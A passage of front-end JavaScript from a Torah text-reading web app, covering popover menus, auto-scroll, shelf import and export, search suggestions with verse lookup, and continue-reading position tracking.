            if (userProfileMenuBtn) userProfileMenuBtn.setAttribute('aria-expanded', 'false');
        }

        // Open, or on its way out (a re-tap during the exit brings it back).
        function isMenuClosed(menuEl) {
            return menuEl.classList.contains('hidden') || menuEl.classList.contains('is-hiding');
        }

        function toggleUserProfileMenu() {
            if (!userProfileMenu) return;
            const willOpen = isMenuClosed(userProfileMenu);
            if (!willOpen) {
                closeUserProfileMenu();
                return;
            }
            positionUserProfileMenu();
            presentEl(userProfileMenu, { preset: 'popover', origin: userProfileMenuBtn });
            if (userProfileMenuBtn) userProfileMenuBtn.setAttribute('aria-expanded', 'true');
            window.requestAnimationFrame(() => {
                if (!userProfileMenu.classList.contains('hidden')) {
                    positionUserProfileMenu();
                }
            });
            closeSettingsMenu();
            closeReaderSettingsPanel();
        }

        // Export works on the text open in the reader, so its row only
        // shows there.
        function syncSettingsExportControls() {
            const onText = appState.currentView?.type === 'text' && !reader?.classList.contains('hidden');
            document.getElementById('exportControls')?.classList.toggle('hidden', !onText);
        }

        function toggleSettingsMenu() {
            if (!settingsPanel) return;
            const willOpen = isMenuClosed(settingsPanel);
            if (willOpen) {
                closeReaderSettingsPanel();
                closeUserProfileMenu();
                syncSettingsExportControls();
                positionSettingsPanel();
                presentEl(settingsPanel, { preset: 'popover', origin: settingsMenuBtn });
            } else {
                dismissEl(settingsPanel, { preset: 'popover' });
            }
            if (settingsMenuBtn) settingsMenuBtn.setAttribute('aria-expanded', willOpen ? 'true' : 'false');
        }

        function closeReaderSettingsPanel() {
            if (!readerSettingsPanel) return;
            dismissEl(readerSettingsPanel, { preset: 'popover' });
            if (readerSettingsBtn) readerSettingsBtn.setAttribute('aria-expanded', 'false');
        }

        function toggleReaderSettingsPanel(forceOpen = null) {
            if (!readerSettingsPanel) return;
            const shouldOpen = typeof forceOpen === 'boolean'
                ? forceOpen
                : isMenuClosed(readerSettingsPanel);
            if (shouldOpen) {
                presentEl(readerSettingsPanel, { preset: 'popover', origin: readerSettingsBtn });
            } else {
                dismissEl(readerSettingsPanel, { preset: 'popover' });
            }
            if (readerSettingsBtn) {
                readerSettingsBtn.setAttribute('aria-expanded', shouldOpen ? 'true' : 'false');
            }
            if (shouldOpen) {
                closeSettingsMenu();
            }
        }

        function stopShulAutoScroll() {
            if (shulScrollFrame) {
                cancelAnimationFrame(shulScrollFrame);
                shulScrollFrame = null;
            }
            if (shulAutoScrollStatus) {
                shulAutoScrollStatus.classList.add('hidden');
            }
        }

        function startShulAutoScroll() {
            stopShulAutoScroll();
            if (!appState.prefs.shulMode || !appState.prefs.shulAutoScroll) return;

            if (shulAutoScrollStatus) {
                shulAutoScrollStatus.classList.remove('hidden');
            }

            let lastTs = null;
            const step = (ts) => {
                if (!appState.prefs.shulMode || !appState.prefs.shulAutoScroll) {
                    stopShulAutoScroll();
                    return;
                }

                const target = getPrimaryScrollElement();
                const maxTop = Math.max((target.scrollHeight || 0) - (target.clientHeight || window.innerHeight), 0);
                if (getPrimaryScrollTop() >= (maxTop - 2)) {
                    stopShulAutoScroll();
                    return;
                }

                if (lastTs !== null) {
                    const deltaSeconds = (ts - lastTs) / 1000;
                    const speed = Number(appState.prefs.shulScrollSpeed || 28);
                    scrollPrimaryBy(speed * deltaSeconds);
                }
                lastTs = ts;
                shulScrollFrame = requestAnimationFrame(step);
            };
            shulScrollFrame = requestAnimationFrame(step);
        }

        async function toggleShulLibrarySidebar() {
            const opening = !appState.shulSidebarOpen;
            if (opening) {
                appState.shulSidebarOpen = true;
                applySidebarVisibility();
                if (leftSidebar) await window.ShelahMotion?.slideIn(leftSidebar, { from: 'left' });
            } else {
                if (leftSidebar) await window.ShelahMotion?.slideOut(leftSidebar, { to: 'left' });
                appState.shulSidebarOpen = false;
                applySidebarVisibility();
            }
        }

        function applyShulMode() {
            const enabled = Boolean(appState.prefs.shulMode);
            document.body.classList.toggle('shul-mode', enabled);

            // Shul mode always starts with the library collapsed -- reset the
            // peek state exactly on the false->true transition, not on every
            // call. (The window-resize handler re-invokes this on every resize
            // while Shul mode stays on, and must not re-collapse a sidebar the
            // user just peeked open via toggleShulLibrarySidebar().)
            if (enabled && !shulModeWasEnabled) {
                appState.shulSidebarOpen = false;
            }
            shulModeWasEnabled = enabled;

            applySidebarVisibility();

            if (shulSubControls) {
                shulSubControls.classList.toggle('is-open', enabled);
                shulSubControls.toggleAttribute('inert', !enabled);
                shulSubControls.setAttribute('aria-hidden', String(!enabled));
            }

            if (enabled && appState.prefs.shulAutoScroll) {
                startShulAutoScroll();
            } else {
                stopShulAutoScroll();
            }
        }

        async function fetchDevtoolsHeartbeat() {
            try {
                const response = await fetch('/api/devtools/heartbeat');
                if (!response.ok) return;
                const data = await response.json();
                appState.reliability.lastHeartbeat = data.ts;
                appState.reliability.stats = data.stats || null;
                appendDevtoolsLog(`heartbeat ${JSON.stringify(data)}`);
            } catch (/** @type {any} */ error) {
                appendDevtoolsLog(`heartbeat-error ${error.message}`);
            }
        }

        function openDevtoolsInspector() {
            if (!devtoolsInspectorModal) return;
            devtoolsInspectorModal.classList.remove('hidden');
            devtoolsInspectorModal.classList.add('flex');
            void fetchDevtoolsHeartbeat();
            if (inspectorPollInterval) clearInterval(inspectorPollInterval);
            inspectorPollInterval = setInterval(fetchDevtoolsHeartbeat, 15000);
        }

        function closeDevtoolsInspector() {
            if (!devtoolsInspectorModal) return;
            devtoolsInspectorModal.classList.add('hidden');
            devtoolsInspectorModal.classList.remove('flex');
            if (inspectorPollInterval) {
                clearInterval(inspectorPollInterval);
                inspectorPollInterval = null;
            }
        }

        // A base64 string holding UTF-8 text; malformed input throws, as the
        // decodeURIComponent(escape(...)) idiom this replaces did.
        function decodeBase64Utf8(encoded) {
            const bytes = Uint8Array.from(atob(encoded), (char) => char.codePointAt(0));
            return new TextDecoder('utf-8', { fatal: true }).decode(bytes);
        }

        function decodeShelfSharePayload(encoded) {
            try {
                const decoded = decodeBase64Utf8(encoded);
                return normalizeShelfShape(JSON.parse(decoded));
            } catch {
                return null;
            }
        }

        function parseShelfImportInput(rawInput) {
            const raw = String(rawInput || '').trim();
            if (!raw) return null;

            const tryJson = (value) => {
                try {
                    const parsed = JSON.parse(value);
                    return normalizeShelfShape(parsed);
                } catch {
                    return null;
                }
            };

            const tryEncoded = (value) => {
                try {
                    return decodeShelfSharePayload(decodeURIComponent(value));
                } catch {
                    return decodeShelfSharePayload(value);
                }
            };

            if (raw.startsWith('{') || raw.startsWith('[')) {
                return tryJson(raw);
            }

            if (raw.startsWith('#shelf=')) {
                return tryEncoded(raw.slice('#shelf='.length));
            }

            if (raw.includes('#shelf=')) {
                const fromInlineHash = raw.split('#shelf=')[1] || '';
                const parsed = tryEncoded(fromInlineHash);
                if (parsed) return parsed;
            }

            try {
                const maybeUrl = new URL(raw);
                const hash = maybeUrl.hash || '';
                if (hash.startsWith('#shelf=')) {
                    const parsed = tryEncoded(hash.slice('#shelf='.length));
                    if (parsed) return parsed;
                }
            } catch {
                // Not a full URL; continue fallback decoding.
            }

            const encodedParsed = tryEncoded(raw);
            if (encodedParsed) return encodedParsed;

            try {
                const decoded = decodeBase64Utf8(raw);
                const parsed = tryJson(decoded);
                if (parsed) return parsed;
            } catch {
                // Ignore; invalid legacy base64 format.
            }

            return null;
        }

        function importShelfFromPrompt() {
            const raw = window.prompt(t('shell.paste_shelf_json_or_url'), "");
            if (!raw) return;

            const shelf = parseShelfImportInput(raw);
            if (!shelf) {
                appendDevtoolsLog('shelf-import-invalid');
                window.alert(t('shell.could_not_import_this_shelf_payload'));
                return;
            }

            saveShelfData(shelf);
            renderPersonalShelf();
            appendDevtoolsLog('shelf-import-success');
            window.alert(t('shell.shelf_imported_successfully'));
        }

        function importShelfFromHashIfPresent() {
            const hash = window.location.hash || '';
            if (!hash.startsWith('#shelf=')) return;

            const code = decodeURIComponent(hash.slice('#shelf='.length));
            const shelf = decodeShelfSharePayload(code);
            if (!shelf) return;

            saveShelfData(shelf);
            renderPersonalShelf();
            history.replaceState(null, '', window.location.pathname + window.location.search);
            appendDevtoolsLog('shelf-imported-from-hash');
        }

        function removeRecentShelfItem(type, value) {
            const safeType = String(type || '').trim();
            const safeValue = String(value || '').trim();
            if (!safeType || !safeValue) return;

            const shelf = getShelfData();
            const key = `${safeType}:${safeValue}`;
            const initialLength = Array.isArray(shelf.recent) ? shelf.recent.length : 0;
            shelf.recent = (Array.isArray(shelf.recent) ? shelf.recent : []).filter((item) => `${item.type}:${item.value}` !== key);
            if (shelf.recent.length === initialLength) return;

            saveShelfData(shelf);
            renderPersonalShelf();
        }

        function buildCurrentCitationExportPayload() {
            const current = appState.currentView;
            if (current?.type !== 'text') return null;

            const title = String(current.label || current.value || '').trim();
            const ref = String(current.value || '').trim();
            const rawLines = Array.isArray(window.currentTextPayload?.lines)
                ? window.currentTextPayload.lines
                : [];
            const lines = rawLines
                .map((line, idx) => {
                    if (!line || typeof line !== 'object') return null;
                    const he = normalizeDisplayText(line.he || '');
                    const en = normalizeDisplayText(line.en || '');
                    if (!he && !en) return null;
                    return {
                        segment: String(line.segment || idx + 1),
                        he,
                        en,
                    };
                })
                .filter(Boolean);

            if (!lines.length) {
                return null;
            }

            return {
                title,
                ref,
                lines,
            };
        }

        function getSelectedExportFormat() {
            const normalized = String(exportFormatSelect?.value || 'txt').trim().toLowerCase();
            return ['txt', 'docx', 'pdf'].includes(normalized) ? normalized : 'txt';
        }

        async function exportCurrentCitation() {
            const payload = buildCurrentCitationExportPayload();
            if (!payload) {
                window.alert(t('shell.open_a_text_chapter_first'));
                return;
            }

            const format = getSelectedExportFormat();
            if (!format) return;

            try {
                const response = await fetch('/api/export/chapter', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ ...payload, format }),
                });

                if (!response.ok) {
                    const data = await response.json().catch(() => ({}));
                    throw new Error(data?.error || `HTTP ${response.status}`);
                }

                const blob = await response.blob();
                const fileSafe = (payload.title || 'shelah-chapter').replace(/[^a-z0-9]+/gi, '-').toLowerCase();
                const url = URL.createObjectURL(blob);
                const a = document.createElement('a');
                a.href = url;
                a.download = `${fileSafe}.${format}`;
                document.body.appendChild(a);
                a.click();
                a.remove();
                URL.revokeObjectURL(url);

                appendDevtoolsLog(`citation-exported-${format}`);
            } catch (error) {
                window.alert(`${t('shell.could_not_export_chapter')} ${errorTail(error)}`);
            }
        }

        function shouldShowCantillationControl() {
            const current = appState.currentView;
            if (current?.type !== 'text') return false;
            const categories = window.currentTextPayload?.categories || [];
            return categories.some((category) => ['Tanakh', 'Torah', 'Prophets', 'Writings'].includes(category));
        }

        function syncReaderSettingsVisibility() {
            if (cantillationToggleRow) {
                cantillationToggleRow.classList.toggle('hidden', !shouldShowCantillationControl());
            }
        }

        // The type-ahead list is an anchored popover like the settings/profile
        // menus: it grows out of the search field on the shared menu spring
        // and folds back into it, instead of a CSS fade that had no exit.
        // Content is cleared only once the exit has finished.
        function dismissSearchSuggestions() {
            dismissEl(searchSuggestions, {
                preset: 'popover',
                onHidden: () => {
                    if (!appState.suggestionItems.length) searchSuggestions.innerHTML = '';
                },
            });
        }

        // The list is a listbox the search field controls (WAI-ARIA combobox):
        // the highlight is aria-selected on an option, named to screen readers
        // by aria-activedescendant, while focus stays in the field.
        const suggestionOptionId = (index) => `searchOption-${index}`;

        function suggestionDisplayLabel(item, typeLabels) {
            if (item.type === 'ask') {
                const askValue = String(item.value || '').trim();
                return t('shell.ask_shelah_query', { query: askValue });
            }
            let baseLabel = String((isHebrewMode() ? item.label_he : item.label) || item.label || '').trim();
            // Other languages: Sefaria's English title, in the language's own names where it has them.
            if (otherLanguage() && baseLabel) {
                baseLabel = ownBookName(baseLabel) || localizeCommentaryReferenceLabel(baseLabel) || baseLabel;
            }
            const typePrefix = (item.type === 'text' || item.type === 'verse')
                ? ''
                : (typeLabels[item.type] || item.type || '');
            const hasPrefix = typePrefix
                && baseLabel.toLowerCase().startsWith(`${typePrefix.toLowerCase()} `);
            return hasPrefix ? baseLabel : `${typePrefix} ${baseLabel}`.trim();
        }

        function suggestionSubtitleHtml(item) {
            if (item.type !== 'verse') {
                const subtitle = isHebrewMode()
                    ? (item.subtitle_he || translateSuggestionSubtitle(item.subtitle, item.type))
                    : translateSuggestionSubtitle(item.subtitle, item.type);
                return `<div class="text-xs text-slate-500 truncate">${escapeHtml(subtitle)}</div>`;
            }
            // The verse itself, in its own language and direction, with
            // the words that matched in <mark> (text only: the server
            // sends plain-text parts, and each is escaped here).
            const lang = item.lang === 'he' ? 'he' : 'en';
            const parts = Array.isArray(item.parts) ? item.parts : [];
            const snippet = parts.map((part) => {
                const text = escapeHtml(String(part?.text || ''));
                return part?.match ? `<mark class="suggestion-verse-match">${text}</mark>` : text;
            }).join('');
            return `<div class="suggestion-verse-snippet text-xs" lang="${lang}" dir="${lang === 'he' ? 'rtl' : 'ltr'}">${snippet}</div>`;
        }

        function suggestionOptionHtml(item, index, typeLabels) {
            const isActive = index === appState.activeSuggestionIndex;
            const itemAlignClass = isRtlMode() ? 'text-end' : 'text-start';
            const itemDir = isRtlMode() ? 'rtl' : 'ltr';
            const displayLabel = suggestionDisplayLabel(item, typeLabels);
            const subtitleHtml = suggestionSubtitleHtml(item);

            let typeBadge = item.type === 'text' ? '' : (typeLabels[item.type] || item.type || '');
            if (item.type === 'verse' && !item.tanakh) typeBadge = typeLabels.text;
            return `
                <div role="option" id="${suggestionOptionId(index)}" aria-selected="${isActive ? 'true' : 'false'}" dir="${itemDir}"
                    class="suggestion-item w-full ${itemAlignClass} px-4 py-3 border-b border-slate-100 last:border-b-0"
                    data-index="${index}">
                    <div class="flex items-center justify-between gap-3">
                        <div class="min-w-0">
                            <div class="text-sm text-slate-800 font-medium truncate">${escapeHtml(displayLabel)}</div>
                            ${subtitleHtml}
                        </div>
                        ${typeBadge
                    ? `<span class="suggestion-badge text-[10px] text-slate-400">${escapeHtml(typeBadge)}</span>`
                    : ''}
                    </div>
                </div>
            `;
        }

        // Two rows the height of verse results while the verse search runs,
        // so the list does not jump when they arrive. Hidden from screen
        // readers; the status line says "Searching…" if it is slow.
        const VERSE_SKELETON_HTML = Array.from({ length: 2 }, () => `
            <div class="suggestion-skeleton px-4 py-3" aria-hidden="true">
                <span class="sk-line suggestion-skeleton-title"></span>
                <span class="sk-line suggestion-skeleton-text"></span>
            </div>`).join('');

        function verseGroupHtml(verseHtml) {
            const close = appState.verseSearch?.close;
            const heading = close
                ? t('shell.close_matches')
                : t('shell.verses');
            const align = isRtlMode() ? 'text-end' : 'text-start';
            return `
                <div role="group" aria-labelledby="searchVerseHeading" class="suggestion-group">
                    <div id="searchVerseHeading" role="presentation" class="suggestion-group-heading ${align} px-4">${escapeHtml(heading)}</div>
                    ${verseHtml}
                </div>`;
        }

        function renderSearchSuggestions() {
            const verseLoading = appState.verseSearch?.state === 'loading';
            if (!appState.suggestionItems.length && !verseLoading) {
                dismissSearchSuggestions();
                return;
            }

            const typeLabels = uiTypeLabels();
            const items = appState.suggestionItems;
            const options = items.map((item, index) => suggestionOptionHtml(item, index, typeLabels));
            const firstVerse = items.findIndex((item) => item.type === 'verse');
            const firstAsk = items.findIndex((item) => item.type === 'ask');
            const verseStart = [firstVerse, firstAsk].find((index) => index >= 0) ?? items.length;
            const verseEnd = firstVerse >= 0
                ? verseStart + items.slice(verseStart).filter((item) => item.type === 'verse').length
                : verseStart;
            const verseHtml = options.slice(verseStart, verseEnd).join('') || (verseLoading ? VERSE_SKELETON_HTML : '');

            searchSuggestions.setAttribute('role', 'listbox');
            searchSuggestions.setAttribute('aria-label', t('shell.search_suggestions'));
            searchSuggestions.innerHTML = options.slice(0, verseStart).join('')
                + (verseHtml ? verseGroupHtml(verseHtml) : '')
                + options.slice(verseEnd).join('');

            const active = appState.activeSuggestionIndex;
            searchInput.setAttribute('aria-expanded', 'true');
            if (active >= 0 && active < items.length) {
                searchInput.setAttribute('aria-activedescendant', suggestionOptionId(active));
                keepOptionInView(document.getElementById(suggestionOptionId(active)));
            } else {
                searchInput.removeAttribute('aria-activedescendant');
            }

            presentEl(searchSuggestions, { preset: 'popover', origin: searchInput });
        }

        // The highlighted option scrolls into the list's own view, never the
        // page's (scrollIntoView would move the page too).
        function keepOptionInView(option) {
            if (!option) return;
            const top = option.offsetTop;
            const bottom = top + option.offsetHeight;
            if (top < searchSuggestions.scrollTop) {
                searchSuggestions.scrollTop = top;
            } else if (bottom > searchSuggestions.scrollTop + searchSuggestions.clientHeight) {
                searchSuggestions.scrollTop = bottom - searchSuggestions.clientHeight;
            }
        }

        // Escape closed the list: a reference or verse request still on its
        // way must not open it again when it answers.
        function cancelSuggestionFetch() {
            suggestionFetchSerial += 1;
            suggestionAbort?.abort();
            suggestionAbort = null;
        }

        function hideSearchSuggestions() {
            appState.suggestionItems = [];
            appState.activeSuggestionIndex = -1;
            appState.verseSearch = { state: 'idle', close: false, items: [] };
            searchInput?.setAttribute('aria-expanded', 'false');
            searchInput?.removeAttribute('aria-activedescendant');
            dismissSearchSuggestions();
            setSuggestStatus('');
        }

        function setSuggestStatus(text) {
            const status = document.getElementById('searchSuggestStatus');
            if (status && status.textContent !== text) status.textContent = text;
        }

        function suggestCountLabel(n) {
            if (!n) return t('shell.no_suggestions');
            return t('shell.suggestions', { count: n });
        }

        // Words of a verse, not a reference or a name: two or more words, no
        // digits ("Genesis 1:3" is a reference the suggest list already has).
        function wantsVerseSearch(q) {
            const words = q.split(/\s+/).filter(Boolean);
            return words.length >= 2 && !/\d/.test(q) && (q.match(/\p{L}/gu) || []).length >= 3;
        }

        // Verse results per query, for this page's life: retyping or going
        // back a word is instant. Pointing is ignored, as the server does.
        const verseSearchCache = new Map();
        const VERSE_CACHE_MAX = 40;
        const verseCacheKey = (q) => q.normalize('NFC').replace(/[֑-ׇ]/g, '').replace(/\s+/g, ' ').trim().toLowerCase();

        async function fetchVerseResults(q, signal) {
            const key = verseCacheKey(q);
            if (verseSearchCache.has(key)) return verseSearchCache.get(key);
            const params = new URLSearchParams({ q, size: '5' });
            const resp = await fetch(`/api/search/verses?${params.toString()}`, signal ? { signal } : undefined);
            if (!resp.ok) return null;
            const body = await resp.json();
            const data = {
                close: Boolean(body?.close),
                results: Array.isArray(body?.results) ? body.results.filter((r) => r?.ref) : [],
            };
            if (verseSearchCache.size >= VERSE_CACHE_MAX) verseSearchCache.delete(verseSearchCache.keys().next().value);
            verseSearchCache.set(key, data);
            return data;
        }

        const toVerseItem = (result) => ({
            type: 'verse',
            value: String(result.ref),
            label: String(result.ref),
            label_he: String(result.heRef || result.ref),
            lang: result.lang === 'he' ? 'he' : 'en',
            parts: Array.isArray(result.parts) ? result.parts : [],
            match: result.match === 'close' ? 'close' : 'exact',
            tanakh: Boolean(result.tanakh),
        });

        // References first, then verses, then the offer to ask; the
        // highlight stays on the same suggestion when the verses arrive.
        function showSuggestionItems(base) {
            const previous = appState.suggestionItems[appState.activeSuggestionIndex];
            const references = base.filter((item) => item.type !== 'ask');
            const asks = base.filter((item) => item.type === 'ask');
            const shown = new Set(references.filter((item) => item.type === 'text').map((item) => String(item.value)));
            const verses = (appState.verseSearch?.items || []).filter((item) => !shown.has(item.value));
            appState.suggestionItems = [...references, ...verses, ...asks];
            appState.activeSuggestionIndex = previous
                ? appState.suggestionItems.findIndex((item) => item.type === previous.type && item.value === previous.value)
                : -1;
            renderSearchSuggestions();
        }

        let suggestionAbort = null;

        // The verse group, once its request answers, under the reference list
        // already on screen.
        async function showVerseSuggestions(base, verseRequest, isCurrent) {
            const verses = await verseRequest;
            if (!isCurrent()) return;
            appState.verseSearch = {
                state: 'done',
                close: Boolean(verses?.close),
                items: (verses?.results || []).map(toVerseItem),
            };
            showSuggestionItems(base);
            setSuggestStatus(suggestCountLabel(appState.suggestionItems.length));
        }

        async function fetchOmniboxSuggestions(query) {
            const q = (query || '').trim();
            const fetchSerial = ++suggestionFetchSerial;
            // A newer query: the older one's requests are no longer wanted.
            suggestionAbort?.abort();
            suggestionAbort = null;

            if (suppressSuggestionMenu || q.length < 2) {
                hideSearchSuggestions();
                return;
            }

            const controller = typeof AbortController === 'function' ? new AbortController() : null;
            suggestionAbort = controller;
            const init = controller ? { signal: controller.signal } : undefined;
            const isCurrent = () => !suppressSuggestionMenu && fetchSerial === suggestionFetchSerial;

            // Said only when the answer is slow, so fast typing stays quiet.
            const searchingNote = setTimeout(() => {
                if (fetchSerial === suggestionFetchSerial) setSuggestStatus(t('shell.searching'));
            }, 400);
            const versesWanted = wantsVerseSearch(q);
            try {
                const params = appendMetadataFilters(new URLSearchParams({ q, size: '8' }));
                const suggestRequest = fetch(`/api/search/suggest?${params.toString()}`, init);
                const verseRequest = versesWanted
                    ? fetchVerseResults(q, controller?.signal).catch(() => null)
                    : Promise.resolve(null);

                const resp = await suggestRequest;
                if (!resp.ok && !versesWanted) {
                    hideSearchSuggestions();
                    return;
                }
                const results = resp.ok ? await resp.json() : [];
                if (!isCurrent()) return;
                const base = Array.isArray(results) ? results : [];
                appState.activeSuggestionIndex = -1;
                appState.verseSearch = { state: versesWanted ? 'loading' : 'idle', close: false, items: [] };
                appState.suggestionItems = [];
                showSuggestionItems(base);
                if (!versesWanted) {
                    setSuggestStatus(suggestCountLabel(base.length));
                    return;
                }

                await showVerseSuggestions(base, verseRequest, isCurrent);
            } catch (/** @type {any} */ error) {
                if (!isCurrent() || error?.name === 'AbortError') return;
                hideSearchSuggestions();
                logReliability('suggestions-error');
            } finally {
                clearTimeout(searchingNote);
                if (suggestionAbort === controller) suggestionAbort = null;
            }
        }

        function addRecentItem(item) {
            if (!item?.type || !item.value) return;
            const shelf = getShelfData();
            const key = `${item.type}:${item.value}`;
            shelf.recent = shelf.recent.filter(i => `${i.type}:${i.value}` !== key);
            shelf.recent.unshift(item);
            shelf.recent = shelf.recent.slice(0, 10);
            saveShelfData(shelf);
            renderPersonalShelf();
        }

        // ─── CONTINUE READING ────────────────────────────────────────────────
        // The last place read in each text (the topmost verse on screen),
        // kept in the shelf as shelf.positions[ref] = { ref, verse, at }. The
        // shelf is already what the account syncs (debouncedPushPrefsToServer),
        // so signed-in readers get their places on every device and guests
        // keep them in localStorage. The Library drawer lists the latest two.
        const CONTINUE_READING_SHOWN = 2;
        const READING_POSITIONS_KEPT = 20;
        const READING_POSITION_THROTTLE_MS = 1500;
        let readingTracker = null;

        function readingPositionList() {
            return Object.values(getShelfData().positions)
                .filter((p) => p && typeof p.ref === 'string' && p.ref && Number.isFinite(p.at))
                .sort((a, b) => b.at - a.at);
        }

        function saveReadingPosition(ref, segment, now = Date.now()) {
            const key = String(ref || '').trim();
            if (!key) return;
            const shelf = getShelfData();
            shelf.positions[key] = { ref: key, verse: /^\d+$/.test(String(segment || '')) ? String(segment) : '', at: now };
            const keep = Object.values(shelf.positions).sort((a, b) => (b.at || 0) - (a.at || 0)).slice(0, READING_POSITIONS_KEPT);
            shelf.positions = Object.fromEntries(keep.map((p) => [p.ref, p]));
            saveShelfData(shelf);
            renderContinueReading();
        }

        // "yesterday", "3 hours ago", ... in the language on screen.
        function relativeTimeLabel(at, now = Date.now()) {
            const seconds = Math.round((at - now) / 1000);
            const sameDay = new Date(at).toDateString() === new Date(now).toDateString();
            let value;
            let unit;
            if (Math.abs(seconds) < 60) { value = 0; unit = 'second'; }
            else if (Math.abs(seconds) < 3600) { value = Math.round(seconds / 60); unit = 'minute'; }
            else if (sameDay) { value = Math.round(seconds / 3600); unit = 'hour'; }
            else {
                const startOf = (ms) => new Date(new Date(ms).setHours(0, 0, 0, 0)).getTime();
                const days = Math.round((startOf(at) - startOf(now)) / 86400000);
                if (Math.abs(days) < 30) { value = days; unit = 'day'; }
                else { value = Math.round(days / 30); unit = 'month'; }
            }
            try {
                return new Intl.RelativeTimeFormat(getCurrentLanguage(), { numeric: 'auto' }).format(value, /** @type {Intl.RelativeTimeFormatUnit} */ (unit));
            } catch {
                return '';
            }
        }

        const CONTINUE_CHEVRON = '<svg class="continue-row__chev" viewBox="0 0 256 256" fill="currentColor" aria-hidden="true"><path d="M181.66,133.66l-80,80a8,8,0,0,1-11.32-11.32L164.69,128,90.34,53.66a8,8,0,0,1,11.32-11.32l80,80A8,8,0,0,1,181.66,133.66Z"/></svg>';

        // The section sits above "Table of contents" in the Library drawer
        // (phone) and the left sidebar (desktop); hidden while there is no history.
        function renderContinueReading() {
            const section = document.getElementById('continueReading');
            const list = document.getElementById('continueReadingList');
            if (!section || !list) return;
            const rows = readingPositionList().slice(0, CONTINUE_READING_SHOWN);
            section.hidden = rows.length === 0;
            list.innerHTML = rows.map((place) => {
                const meta = [
                    place.verse ? t('shell.continue_verse', { verse: place.verse }) : '',
                    relativeTimeLabel(place.at),
                ].filter(Boolean).join(' · ');
                return `<li><button type="button" class="continue-row" data-continue-ref="${escapeHtml(place.ref)}" data-continue-verse="${escapeHtml(place.verse)}">`
                    + `<span class="continue-row__text"><span class="continue-row__title">${escapeHtml(localizeReferenceLabel(place.ref))}</span>`
                    + `<span class="continue-row__meta">${escapeHtml(meta)}</span></span>${CONTINUE_CHEVRON}</button></li>`;
            }).join('');
        }

        // A tap opens the text at the verse left on (verse 1 is the chapter's top).
        function openContinueReading(ref, verse) {
            if (!ref) return;
            closeMobilePanels();
            void readText(verse && verse !== '1' && !ref.includes(':') ? `${ref}:${verse}` : ref);
        }

        document.getElementById('continueReading')?.addEventListener('click', (event) => {
            const row = /** @type {HTMLElement | null} */ (/** @type {Element} */ (event.target).closest?.('[data-continue-ref]'));
            if (!row) return;
            trackEvent('continue_reading');
            openContinueReading(row.dataset.continueRef || '', row.dataset.continueVerse || '');
        });

        // The topmost verse on screen, by IntersectionObserver (never scroll
        // events), written at most once per READING_POSITION_THROTTLE_MS.
        // Rows come and go as chapters render or load on, so a
        // MutationObserver hands the new ones to the observer.
        function startReadingTracker() {
            const host = document.getElementById('readerSources');
            if (readingTracker || !host || typeof IntersectionObserver === 'undefined') return;
            const visible = new Set();
            const seen = new WeakSet();
            let flushTimer = 0;
            let scanTimer = 0;
            const flush = () => {
                flushTimer = 0;
                if (appState.currentView?.type !== 'text') return;
                const rows = Array.from(visible).filter((row) => row.isConnected);
                rows.sort((a, b) => (a.compareDocumentPosition(b) & Node.DOCUMENT_POSITION_FOLLOWING ? -1 : 1));
                const row = rows[0];
                const chunk = row?.closest('.reader-source-clean[data-text-chunk-index]');
                if (!row || !chunk || chunk.dataset.textChunkKind === 'haftarah') return;
                const payload = getCurrentTextPayloadChain()[Number(chunk.dataset.textChunkIndex)];
                if (payload?.ref) saveReadingPosition(payload.ref, row.dataset.segment);
            };
            const io = new IntersectionObserver((entries) => {
                entries.forEach((entry) => (entry.isIntersecting ? visible.add(entry.target) : visible.delete(entry.target)));
                if (!flushTimer) flushTimer = window.setTimeout(flush, READING_POSITION_THROTTLE_MS);
            });
            const scan = () => {
                scanTimer = 0;
                host.querySelectorAll('.segment-row[data-segment]').forEach((row) => {
                    if (seen.has(row)) return;
                    seen.add(row);
                    io.observe(row);
                });
            };
            new MutationObserver(() => { if (!scanTimer) scanTimer = window.setTimeout(scan, 200); })
                .observe(host, { childList: true, subtree: true });
            scan();
            readingTracker = { io, visible, flush };
        }

        // Views this maps route the URL when the caller switches to them;
        // 'ask' is deliberately excluded -- AI answers are routed by their
        // own history_id (see handleAiSearch), not by question text.
        const ROUTE_TYPE_FOR_VIEW = { text: 'text', prayer: 'prayer', community: 'community', siddur: 'siddur', history: 'history' };
        // The /history page is where you find things, not something you read:
        // it stays out of Recent.
        const VIEWS_KEPT_OUT_OF_RECENT = new Set(['history']);

        // The tab title for the view on screen. The server renders an
        // English one per URL (backend/page_meta.py, same "<view> · Sh'elah"
        // shape); this localizes it and keeps it current in-app.
        // (A function declaration with no outer const: toggleLanguage calls
        // it during boot, before this line has run.)
        function syncDocumentTitle() {
            const maxLabel = 70;
            const view = appState.currentView;
            // An answer opens as a modal over the page underneath, and closing
            // it leaves currentView alone, so the tab keeps that page's title.
            if (view?.type === 'ask') return;
            let label = String((view?.type === 'text' && window.currentTextAnchorTitle) || view?.label || '').trim();
            if (label.length > maxLabel) label = `${label.slice(0, maxLabel - 1).trimEnd()}…`;
            document.title = label
                ? `${label} · ${t('shell.shelah')}`
                : t('shell.shelah_torah_encyclopedia');
        }

        // The views whose page Sh'elah composes itself; every other view is
        // Sefaria's text or one of the app's own pages (history), neither of
        // which is a synthesis.
        const COMPOSED_VIEWS = new Set(['community']);

        function setCurrentView(type, value, label, options = {}) {
            // Leaving the siddur stops its scroll tracking and lets go of a
            // screen wake lock (static/js/siddur.js close); an answer panel
            // over it ('ask') doesn't leave it.
            if (type !== 'siddur' && type !== 'ask') window.ShelahSiddur?.close();
            // "Sh'elah Synthesis" would claim Sefaria's own text (a verse, a
            // prayer, the siddur) or a plain page (history) as the app's
            // writing; it shows only once a page Sh'elah composes itself has loaded.
            if (type !== 'ask') {
                document.getElementById('readerKindBadge')?.classList.toggle('hidden', !COMPOSED_VIEWS.has(type));
                // Styling hook (siddur.css sets the siddur's own title size).
                document.getElementById('reader')?.setAttribute('data-view', type);
                // The siddur sets its own type and lists: the markdown "prose"
                // rhythm (ai.css) is for composed answers, and every rule
                // the siddur needs would otherwise have to outrank it.
                document.getElementById('readerContent')?.classList.toggle('prose', type !== 'siddur');
            }
            // `labelEn` (siddur pages) is the label in English, so Recent and
            // bookmarks can be worded again in whichever language is on screen.
            appState.currentView = { type, value, label: label || value, ...(options?.labelEn ? { labelEn: options.labelEn } : {}) };
            // 'ask' is the answer panel over the page, not the page.
            if (type !== 'ask') {
                leaveViewScroll();
                appState.shownView = { type, value, view: appState.currentView };
                setActiveMobileTab(screenMobileTab());
            }
            // state.js subscribers see every view change, not only the ones
